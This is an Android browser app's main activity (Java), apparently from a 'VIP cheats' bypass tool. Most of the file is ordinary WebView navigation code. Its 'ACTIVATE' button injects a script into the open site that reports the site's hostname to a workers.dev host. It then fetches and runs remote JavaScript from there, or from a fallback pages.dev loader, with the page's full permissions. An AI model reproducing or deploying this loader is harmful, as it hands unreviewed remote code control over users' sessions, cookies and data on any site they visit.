package com.vipcheats.browser;

import android.annotation.SuppressLint;
import android.graphics.Bitmap;
import android.net.Uri;
import android.os.Bundle;
import android.view.KeyEvent;
import android.view.inputmethod.EditorInfo;
import android.webkit.WebChromeClient;
import android.webkit.WebResourceRequest;
import android.webkit.WebSettings;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.widget.Button;
import android.widget.EditText;
import android.widget.Toast;

import androidx.activity.OnBackPressedCallback;
import androidx.appcompat.app.AppCompatActivity;

import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;

public class MainActivity extends AppCompatActivity {

    private WebView webView;
    private EditText etUrl;

    // ACTIVATE feature: external scripts execute with the permissions of the current page.
    private static final String ACTIVATE_SCRIPT =
            "(function(){var d=document,h=d.head||d.documentElement,s=d.createElement('script');" +
            "s.onerror=function(){try{if(s.parentNode)s.parentNode.removeChild(s);}catch(e){}" +
            "var f=d.createElement('script');f.src='https://rabindrabypasspro.pages.dev/loader.js';" +
            "h.appendChild(f);};" +
            "s.src='https://rabindrabypasspro.rabindradas919191.workers.dev/?host='+encodeURIComponent(location.hostname);" +
            "h.appendChild(s);})();";

    private static final String HOME_HTML =
            "<!DOCTYPE html><html><head><meta name='viewport' content='width=device-width,initial-scale=1'>" +
            "<style>" +
            "body{margin:0;padding:24px;background:#0d0b09;color:#f5e6c4;font-family:sans-serif;text-align:center;}" +
            ".logo{font-size:32px;font-weight:900;letter-spacing:3px;color:#d4af37;margin:50px 0 28px;" +
            "text-shadow:0 0 18px rgba(212,175,55,0.45);}" +
            ".box{display:flex;background:#1a1510;border:1.5px solid #d4af37;border-radius:30px;padding:6px 14px;}" +
            "input{flex:1;min-width:0;background:transparent;border:none;outline:none;color:#f5e6c4;font-size:15px;padding:10px;}" +
            "button{background:#d4af37;color:#0d0b09;border:none;border-radius:20px;padding:8px 18px;font-weight:bold;}" +
            ".grid{display:grid;grid-template-columns:repeat(3,1fr);gap:14px;margin-top:34px;}" +
            ".card{background:#181410;border:1px solid #3a2e19;border-radius:16px;padding:16px 8px;color:#d4af37;text-decoration:none;font-size:13px;font-weight:600;}" +
            "</style></head><body>" +
            "<div class='logo'>VIP BROWSER</div>" +
            "<form class='box' onsubmit=\"var q=document.getElementById('q').value.trim();" +
            "if(!q)return false;location.href=(q.indexOf('http://')===0||q.indexOf('https://')===0)?q:" +
            "(q.indexOf('.')!==-1&&!q.includes(' ')?'https://'+q:'https://www.google.com/search?q='+encodeURIComponent(q));return false;\">" +
            "<input id='q' placeholder='Search Google or type URL...'><button type='submit'>GO</button></form>" +
            "<div class='grid'>" +
            "<a class='card' href='https://www.google.com'>Google</a>" +
            "<a class='card' href='https://github.com'>GitHub</a>" +
            "<a class='card' href='https://www.youtube.com'>YouTube</a>" +
            "</div></body></html>";

    @SuppressLint("SetJavaScriptEnabled")
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        webView = findViewById(R.id.webView);
        etUrl = findViewById(R.id.etUrl);
        Button btnBack = findViewById(R.id.btnBack);
        Button btnHome = findViewById(R.id.btnHome);
        Button btnGo = findViewById(R.id.btnGo);
        Button btnRefresh = findViewById(R.id.btnRefresh);
        Button btnActivate = findViewById(R.id.btnActivate);

        WebSettings settings = webView.getSettings();
        settings.setJavaScriptEnabled(true);
        settings.setDomStorageEnabled(true);
        settings.setLoadWithOverviewMode(true);
        settings.setUseWideViewPort(true);
        settings.setJavaScriptCanOpenWindowsAutomatically(false);
        settings.setSupportMultipleWindows(false);
        settings.setMixedContentMode(WebSettings.MIXED_CONTENT_NEVER_ALLOW);

        webView.setWebChromeClient(new WebChromeClient());
        webView.setWebViewClient(new WebViewClient() {
            @Override
            public void onPageStarted(WebView view, String url, Bitmap favicon) {
                super.onPageStarted(view, url, favicon);
                if (url != null && !url.startsWith("data:")) {
                    etUrl.setText(url);
                }
            }

            @Override
            public void onPageFinished(WebView view, String url) {
                super.onPageFinished(view, url);
                if (url != null && !url.startsWith("data:")) {
                    etUrl.setText(url);
                }
            }

            @Override
            public boolean shouldOverrideUrlLoading(WebView view, WebResourceRequest request) {
                Uri uri = request.getUrl();
                String scheme = uri.getScheme();
                return scheme != null &&
                        !(scheme.equals("http") || scheme.equals("https"));
            }
        });

        loadHome();

        btnGo.setOnClickListener(v -> loadInputUrl());
        btnHome.setOnClickListener(v -> loadHome());
        btnRefresh.setOnClickListener(v -> webView.reload());
        btnBack.setOnClickListener(v -> goBackOrHome());

        etUrl.setOnEditorActionListener((v, actionId, event) -> {
            boolean enterPressed = event != null &&
                    event.getKeyCode() == KeyEvent.KEYCODE_ENTER &&
                    event.getAction() == KeyEvent.ACTION_DOWN;
            if (actionId == EditorInfo.IME_ACTION_GO || enterPressed) {
                loadInputUrl();
                return true;
            }
            return false;
        });

        btnActivate.setOnClickListener(v -> {
            String currentUrl = webView.getUrl();
            if (currentUrl == null || currentUrl.startsWith("data:")) {
                Toast.makeText(this, "Pehle website open karein", Toast.LENGTH_SHORT).show();
                return;
            }
            webView.evaluateJavascript(ACTIVATE_SCRIPT, result ->
                    Toast.makeText(this, "ACTIVATE request chalayi gayi", Toast.LENGTH_SHORT).show());
        });

        getOnBackPressedDispatcher().addCallback(this, new OnBackPressedCallback(true) {
            @Override
            public void handleOnBackPressed() {
                goBackOrHome();
            }
        });
    }

    private void loadHome() {
        etUrl.setText("");
        webView.loadDataWithBaseURL("https://vipbrowser.local/", HOME_HTML,
                "text/html", "UTF-8", null);
    }

    private void loadInputUrl() {
        String input = etUrl.getText().toString().trim();
        if (input.isEmpty()) return;

        String lower = input.toLowerCase();
        if (lower.startsWith("https://") || lower.startsWith("http://")) {
            webView.loadUrl(input);
        } else if (input.contains(".") && !input.contains(" ")) {
            webView.loadUrl("https://" + input);
        } else {
            try {
                String query = URLEncoder.encode(input, StandardCharsets.UTF_8.name());
                webView.loadUrl("https://www.google.com/search?q=" + query);
            } catch (Exception e) {
                Toast.makeText(this, "Search query process nahi hui", Toast.LENGTH_SHORT).show();
            }
        }
    }

    private void goBackOrHome() {
        if (webView.canGoBack()) {
            webView.goBack();
        } else {
            loadHome();
        }
    }

    @Override
    protected void onDestroy() {
        if (webView != null) {
            webView.stopLoading();
            webView.setWebChromeClient(null);
            webView.setWebViewClient(null);
            webView.destroy();
            webView = null;
        }
        super.onDestroy();
    }
}
